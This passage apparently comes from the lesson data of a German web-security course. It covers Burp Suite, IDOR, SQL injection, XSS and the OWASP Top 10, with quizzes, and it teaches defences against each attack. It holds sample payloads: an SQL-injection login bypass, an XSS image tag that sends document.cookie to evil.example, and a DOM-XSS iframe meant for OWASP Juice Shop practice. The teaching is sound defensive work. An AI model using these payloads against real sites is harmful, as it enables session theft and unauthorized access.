${todo('burp', ['Burp Suite Community installiert und den Burp-Browser geöffnet', 'Den Login-Request des Juice Shop abgefangen und gelesen', 'Eine Anfrage in den Repeater geschickt und erneut gesendet', 'Den Warenkorb eines anderen Kunden gesehen (IDOR)'])}

${deep('Intruder, Decoder und Co.', `
<p>Burp hat noch mehr Werkzeuge: <strong>Intruder</strong> schickt eine Anfrage automatisch mit vielen Varianten (z. B. Passwortlisten – in der Community-Version gebremst), <strong>Decoder</strong> wandelt Base64, URL-Kodierung und Hex um, <strong>Comparer</strong> zeigt Unterschiede zwischen zwei Antworten. Die freie Alternative zu Burp heißt <strong>OWASP ZAP</strong>.</p>`)}
`,
    checks: [
      { after: 'proxy', q: 'Warum ist es eine Lücke, wenn nur der Browser die Eingabe prüft?', a: ['Mit einem Proxy lässt sich die Anfrage nach der Prüfung ändern', 'Browser prüfen falsch', 'Ist es nicht'], c: 0, why: 'Alles, was den Browser verlässt, kann verändert werden. Der Server muss selbst prüfen.' },
      { after: 'intercept', q: 'Was macht „Forward“ in Burp?', a: ['Schickt die (geänderte) Anfrage weiter an den Server', 'Löscht die Anfrage', 'Speichert die Seite'], c: 0, why: 'Forward lässt die angehaltene Anfrage weiter, Drop verwirft sie.' },
      { after: 'repeater', q: 'Du änderst /rest/basket/6 auf /rest/basket/1 und siehst einen fremden Warenkorb. Wie heißt diese Lücke?', a: ['IDOR / Broken Access Control', 'SQL-Injection', 'XSS'], c: 0, why: 'Der Server prüft nicht, ob das angefragte Objekt dir gehört.' },
    ],
    quiz: [
      { q: 'Was ist Burp Suite im Kern?', a: ['Ein Virenscanner', 'Ein Proxy, der HTTP-Verkehr abfangen und verändern kann', 'Ein Passwort-Manager', 'Ein Webserver'], c: 1, why: 'Burp sitzt zwischen Browser und Server.' },
      { q: 'Wozu dient der Repeater?', a: ['Eine Anfrage verändern und beliebig oft erneut senden', 'Seiten automatisch neu laden', 'Pakete auf der Leitung mitschneiden', 'Passwörter speichern'], c: 0, why: 'Ideal, um auszuprobieren, wie der Server auf veränderte Eingaben reagiert.' },
      { q: 'Wie verhindert man IDOR?', a: ['IDs verstecken', 'Bei jeder Anfrage auf dem Server prüfen, ob das Objekt dem Nutzer gehört', 'Nur HTTPS nutzen', 'Den Browser-Cache leeren'], c: 1, why: 'Zufällige IDs erschweren das Raten nur. Die Berechtigungsprüfung auf dem Server ist der echte Schutz.' },
      { q: 'Wie heißt die kostenlose Open-Source-Alternative zu Burp?', a: ['Wireshark', 'OWASP ZAP', 'Nmap', 'Metasploit'], c: 1, why: 'ZAP (Zed Attack Proxy) ist ebenfalls ein abfangender Proxy.' },
    ],
  },
  /* ============================================================ */
  {
    id: 'web-vulns', level: 'security', icon: '💉', color: '#8b7bff', minutes: 15,
    title: 'Die häufigsten Web-Lücken',
    summary: 'SQL-Injection, XSS und Broken Access Control verstehen, selbst ausprobieren und richtig verhindern.',
    body: `
<h2 id="top10">Die OWASP Top 10</h2>
<p>Die <strong>OWASP Top 10</strong> ist die bekannteste Liste der häufigsten Web-Risiken. In der Ausgabe von 2021 stehen ganz oben <strong>Broken Access Control</strong>, <strong>Cryptographic Failures</strong> und <strong>Injection</strong>. Drei Lücken-Arten begegnen dir dabei immer wieder – die schauen wir uns an.</p>
${analogy('Fast alle Web-Lücken haben dieselbe Ursache: Die Anwendung vertraut etwas, das der Nutzer kontrolliert. Einer Eingabe, einer ID, einem Cookie.')}

<h2 id="sqli">SQL-Injection</h2>
<p>Viele Apps bauen Datenbank-Abfragen, indem sie die Eingabe einfach in einen Text einsetzen:</p>
<pre class="code">"SELECT * FROM users WHERE email = '" + email + "' AND password = '" + pass + "'"</pre>
<p>Tippt jemand als E-Mail <code>' OR 1=1--</code>, wird daraus:</p>
<pre class="code">SELECT * FROM users WHERE email = '' OR 1=1<span class="c">--' AND password = '...'</span></pre>
<p>Das <code>'</code> beendet den Text, <code>OR 1=1</code> ist immer wahr, und <code>--</code> macht den Rest (die Passwort-Prüfung) zum Kommentar. Ergebnis: alle Benutzer, und die App loggt dich als den ersten ein – oft den Admin. Probier es:</p>
<div data-widget="sqli"></div>
<p><strong>Schutz:</strong> <em>Prepared Statements</em> (parametrisierte Abfragen). Die Abfrage und die Daten werden getrennt an die Datenbank geschickt, die Eingabe kann nie zu SQL-Code werden. Schalte es oben im Labor ein.</p>

<h2 id="xss">Cross-Site Scripting (XSS)</h2>
<p>Bei XSS schmuggelt ein Angreifer JavaScript in eine Seite, das dann im Browser <em>anderer</em> Nutzer läuft. Beispiel: Ein Kommentarfeld speichert die Eingabe und zeigt sie ungefiltert an. Der Angreifer kommentiert:</p>
<pre class="code">&lt;img src=x onerror="fetch('https://evil.example/?c='+document.cookie)"&gt;</pre>
<p>Jeder, der die Seite öffnet, schickt seine Cookies an den Angreifer (siehe Lektion „Cookies, Sessions &amp; Login“).</p>
<ul>
<li><strong>Schutz 1:</strong> Ausgaben immer <em>kodieren</em>: <code>&lt;</code> wird zu <code>&amp;lt;</code>, dann ist es nur noch Text. Moderne Frameworks (React, Vue, Angular) machen das automatisch.</li>
<li><strong>Schutz 2:</strong> <code>HttpOnly</code>-Cookies, damit Skripte die Session nicht lesen können.</li>
<li><strong>Schutz 3:</strong> eine <em>Content Security Policy</em> (CSP), die nur Skripte von erlaubten Quellen zulässt.</li>
</ul>

<h2 id="access">Broken Access Control</h2>
<p>Die häufigste Lücke überhaupt: Der Server prüft nicht, ob du etwas darfst. Beispiele: <code>/rest/basket/1</code> zeigt jeden Warenkorb (IDOR, siehe Burp-Lektion), <code>/admin</code> ist nur im Menü versteckt, aber nicht geschützt, oder ein normaler Nutzer kann per Anfrage <code>"role":"admin"</code> mitschicken.</p>
${warn('„Den Link sieht ja keiner“ ist kein Schutz. Angreifer lesen den JavaScript-Code, raten URLs und probieren IDs durch. Jede Anfrage muss auf dem Server auf Berechtigung geprüft werden.')}

<h2 id="juice">Im Juice Shop ausprobieren</h2>
<p>Mit deinem Labor aus der vorletzten Lektion kannst du das alles in echt üben. Die passenden Herausforderungen im Score-Board:</p>
${todo('vulns', ['<b>Login Admin:</b> Log dich mit SQL-Injection im E-Mail-Feld als Admin ein', '<b>DOM XSS:</b> Bring die Suche dazu, <code>&lt;iframe src="javascript:alert(&#96;xss&#96;)"&gt;</code> auszuführen', '<b>View Basket:</b> Sieh dir den Warenkorb eines anderen Kunden an', '<b>Admin Section:</b> Finde die versteckte Admin-Seite'])}

${deep('Die anderen Plätze der Top 10', `
<p>Kurz zusammengefasst: <strong>Cryptographic Failures</strong> (unverschlüsselte Daten, schwache Hashes), <strong>Insecure Design</strong> (Sicherheit gar nicht mitgedacht), <strong>Security Misconfiguration</strong> (Standardpasswörter, offene Admin-Panels, ausführliche Fehlermeldungen), <strong>Vulnerable and Outdated Components</strong> (alte Bibliotheken mit bekannten Lücken), <strong>Identification and Authentication Failures</strong> (kein Schutz vor Passwort-Raten, schwache Sessions), <strong>Software and Data Integrity Failures</strong>, <strong>Logging and Monitoring Failures</strong> (Angriffe bleiben unbemerkt) und <strong>SSRF</strong> (der Server lässt sich dazu bringen, interne Adressen abzurufen).</p>`)}
`,
    checks: [
      { after: 'top10', q: 'Was ist die gemeinsame Ursache fast aller Web-Lücken?', a: ['Die App vertraut Daten, die der Nutzer kontrolliert', 'Zu langsame Server', 'Fehlendes HTTPS'], c: 0, why: 'Eingaben, IDs und Cookies kommen vom Nutzer und müssen auf dem Server geprüft werden.' },
      { after: 'sqli', q: 'Was verhindert SQL-Injection zuverlässig?', a: ['Prepared Statements', 'Ein langes Passwort', 'HTTPS'], c: 0, why: 'Bei parametrisierten Abfragen bleibt die Eingabe immer Daten und wird nie als SQL ausgeführt.' },
      { after: 'xss', q: 'Wo läuft bei XSS der eingeschleuste Code?', a: ['Im Browser der Opfer', 'Auf dem Datenbankserver', 'Im Router'], c: 0, why: 'XSS greift die Nutzer einer Seite an, nicht direkt den Server.' },
      { after: 'access', q: 'Die Admin-Seite ist nur aus dem Menü entfernt. Ist sie geschützt?', a: ['Nein, wer die URL kennt oder rät, kommt hin', 'Ja, ohne Link findet sie niemand', 'Ja, wegen HTTPS'], c: 0, why: 'Verstecken ist kein Schutz. Der Server muss jede Anfrage auf Berechtigung prüfen.' },
    ],
    quiz: [
      { q: 'Wofür steht das `--` in `\' OR 1=1--`?', a: ['Es macht den Rest der SQL-Abfrage zum Kommentar', 'Es subtrahiert 1', 'Es beendet die Verbindung', 'Es ist ein Tippfehler'], c: 0, why: 'In SQL beginnt -- einen Kommentar. So fällt die Passwort-Prüfung weg.' },
      { q: 'Welche Maßnahme hilft gegen XSS?', a: ['Ausgaben kodieren und eine Content Security Policy setzen', 'Prepared Statements', 'Längere Session-IDs', 'Port 443 sperren'], c: 0, why: 'Kodierte Ausgaben werden als Text angezeigt statt als Code ausgeführt; CSP begrenzt erlaubte Skripte.' },
      { q: 'Welche Lücke steht in den OWASP Top 10 (2021) auf Platz 1?', a: ['SQL-Injection', 'Broken Access Control', 'XSS', 'DDoS'], c: 1, why: 'Fehlende oder falsche Berechtigungsprüfungen sind am weitesten verbreitet.' },
      { q: 'Eine Fehlermeldung zeigt dem Nutzer „SQL syntax error near ...“. Warum ist das schlecht?', a: ['Sie verrät, dass die Eingabe ins SQL gelangt', 'Sie sieht unprofessionell aus, sonst nichts', 'Sie macht die Seite langsamer', 'Ist nicht schlecht'], c: 0, why: 'Detaillierte Fehler sind eine Sicherheits-Fehlkonfiguration und helfen Angreifern.' },
    ],
  },
];
